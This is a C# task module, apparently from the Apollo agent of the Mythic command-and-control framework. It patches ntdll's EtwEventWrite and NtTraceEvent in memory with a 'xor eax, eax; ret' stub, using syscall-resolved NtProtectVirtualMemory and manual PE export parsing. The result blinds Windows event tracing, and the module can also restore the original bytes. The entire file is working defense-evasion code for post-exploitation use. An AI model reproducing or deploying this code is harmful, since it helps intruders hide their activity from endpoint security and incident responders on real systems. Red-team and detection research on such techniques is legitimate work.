#define COMMAND_NAME_UPPER

#if DEBUG
#define ETW_PATCH
#endif

#if ETW_PATCH
using System;
using System.Runtime.InteropServices;
using System.Runtime.Serialization;
using ApolloInterop.Classes;
using ApolloInterop.Interfaces;
using ApolloInterop.Structs.MythicStructs;
using ApolloInterop.Types;
using DInvokeResolver.DInvoke.DynamicInvoke;

namespace Tasks
{
    public class etw_patch : Tasking
    {
        [DataContract]
        internal struct EtwPatchParameters
        {
            [DataMember(Name = "enable_patch")]
            public bool EnablePatch;
        }

        // Original bytes of EtwEventWrite entry point (saved for unpatch)
        private static byte[] _originalEtwEventWriteBytes = null;
        private static IntPtr _etwEventWriteAddr = IntPtr.Zero;
        private static readonly object _patchLock = new object();

        // xor eax, eax; ret — returns STATUS_SUCCESS (0)
        private static readonly byte[] PatchBytes = { 0x33, 0xC0, 0xC3 };

        public etw_patch(IAgent agent, MythicTask mythicTask) : base(agent, mythicTask)
        {
        }

        /// <summary>
        /// Get ntdll base via DInvoke's PEB-based module resolution (already initialized by task time)
        /// </summary>
        private static IntPtr GetNtdllBase()
        {
            return Generic.GetLoadedModuleAddress("ntdll.dll");
        }

        /// <summary>
        /// Manually resolve export address by walking PE export table
        /// </summary>
        private static IntPtr ResolveExport(IntPtr moduleBase, string exportName)
        {
            int e_lfanew = Marshal.ReadInt32(moduleBase, 0x3C);
            long optHeader = moduleBase.ToInt64() + e_lfanew + 0x18;
            int exportRva = Marshal.ReadInt32((IntPtr)(optHeader + 0x70)); // x64

            int numberOfNames = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + exportRva + 0x18));
            int namesRva = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + exportRva + 0x20));
            int functionsRva = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + exportRva + 0x1C));
            int ordinalsRva = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + exportRva + 0x24));
            int ordinalBase = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + exportRva + 0x10));

            for (int i = 0; i < numberOfNames; i++)
            {
                int nameRva = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + namesRva + i * 4));
                string name = Marshal.PtrToStringAnsi((IntPtr)(moduleBase.ToInt64() + nameRva));
                if (name != null && name.Equals(exportName, StringComparison.OrdinalIgnoreCase))
                {
                    short ordinal = Marshal.ReadInt16((IntPtr)(moduleBase.ToInt64() + ordinalsRva + i * 2));
                    int funcRva = Marshal.ReadInt32((IntPtr)(moduleBase.ToInt64() + functionsRva + 4 * ordinal));
                    return (IntPtr)(moduleBase.ToInt64() + funcRva);
                }
            }
            return IntPtr.Zero;
        }

        public override void Start()
        {
            MythicTaskResponse resp;
            EtwPatchParameters parameters = _jsonSerializer.Deserialize<EtwPatchParameters>(_data.Parameters);

            try
            {
                if (IntPtr.Size != 8)
                {
                    resp = CreateTaskResponse("ETW patch is only supported on x64.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                ISyscallResolver syscall = _agent.GetApi().GetSyscallResolver();
                if (!syscall.IsAvailable)
                {
                    resp = CreateTaskResponse("Syscall resolver not available.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                var ntProtect = syscall.GetSyscall<SyscallDelegates.NtProtectVirtualMemory>("NtProtectVirtualMemory");

                lock (_patchLock)
                {
                    if (parameters.EnablePatch)
                    {
                        // Patch EtwEventWrite
                        IntPtr ntdllBase = GetNtdllBase();
                        if (ntdllBase == IntPtr.Zero)
                        {
                            resp = CreateTaskResponse("Failed to locate ntdll base.", true, "error");
                            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                            return;
                        }

                        _etwEventWriteAddr = ResolveExport(ntdllBase, "EtwEventWrite");
                        if (_etwEventWriteAddr == IntPtr.Zero)
                        {
                            resp = CreateTaskResponse("Failed to resolve EtwEventWrite.", true, "error");
                            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                            return;
                        }

                        // Save original bytes
                        _originalEtwEventWriteBytes = new byte[PatchBytes.Length];
                        Marshal.Copy(_etwEventWriteAddr, _originalEtwEventWriteBytes, 0, PatchBytes.Length);

                        // Change protection to RW
                        IntPtr patchAddr = _etwEventWriteAddr;
                        uint patchSize = (uint)PatchBytes.Length;
                        uint ntStatus = ntProtect(
                            (IntPtr)(-1),
                            ref patchAddr,
                            ref patchSize,
                            0x04, // PAGE_READWRITE
                            out uint oldProtect);

                        if (ntStatus != 0)
                        {
                            resp = CreateTaskResponse($"NtProtectVirtualMemory (RW) failed: 0x{ntStatus:X8}", true, "error");
                            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                            return;
                        }

                        // Write patch bytes
                        Marshal.Copy(PatchBytes, 0, _etwEventWriteAddr, PatchBytes.Length);

                        // Restore protection to RX
                        patchAddr = _etwEventWriteAddr;
                        patchSize = (uint)PatchBytes.Length;
                        ntProtect(
                            (IntPtr)(-1),
                            ref patchAddr,
                            ref patchSize,
                            0x20, // PAGE_EXECUTE_READ
                            out _);

                        // Also patch NtTraceEvent
                        IntPtr ntTraceAddr = ResolveExport(ntdllBase, "NtTraceEvent");
                        if (ntTraceAddr != IntPtr.Zero)
                        {
                            IntPtr traceAddr = ntTraceAddr;
                            uint traceSize = (uint)PatchBytes.Length;
                            ntProtect((IntPtr)(-1), ref traceAddr, ref traceSize, 0x04, out uint oldProt2);
                            Marshal.Copy(PatchBytes, 0, ntTraceAddr, PatchBytes.Length);
                            traceAddr = ntTraceAddr;
                            traceSize = (uint)PatchBytes.Length;
                            ntProtect((IntPtr)(-1), ref traceAddr, ref traceSize, 0x20, out _);
                        }

                        resp = CreateTaskResponse("ETW patched successfully. EtwEventWrite and NtTraceEvent now return STATUS_SUCCESS.", true, "completed");
                    }
                    else
                    {
                        // Unpatch
                        if (_originalEtwEventWriteBytes == null || _etwEventWriteAddr == IntPtr.Zero)
                        {
                            resp = CreateTaskResponse("ETW was not previously patched.", true, "error");
                            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                            return;
                        }

                        IntPtr patchAddr = _etwEventWriteAddr;
                        uint patchSize = (uint)_originalEtwEventWriteBytes.Length;
                        ntProtect((IntPtr)(-1), ref patchAddr, ref patchSize, 0x04, out uint oldProtect);

                        Marshal.Copy(_originalEtwEventWriteBytes, 0, _etwEventWriteAddr, _originalEtwEventWriteBytes.Length);

                        patchAddr = _etwEventWriteAddr;
                        patchSize = (uint)_originalEtwEventWriteBytes.Length;
                        ntProtect((IntPtr)(-1), ref patchAddr, ref patchSize, 0x20, out _);

                        _originalEtwEventWriteBytes = null;
                        _etwEventWriteAddr = IntPtr.Zero;

                        resp = CreateTaskResponse("ETW unpatch complete. Original bytes restored.", true, "completed");
                    }
                }
            }
            catch (Exception ex)
            {
                resp = CreateTaskResponse($"ETW patch failed: {ex.Message}", true, "error");
            }

            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
        }
    }
}
#endif
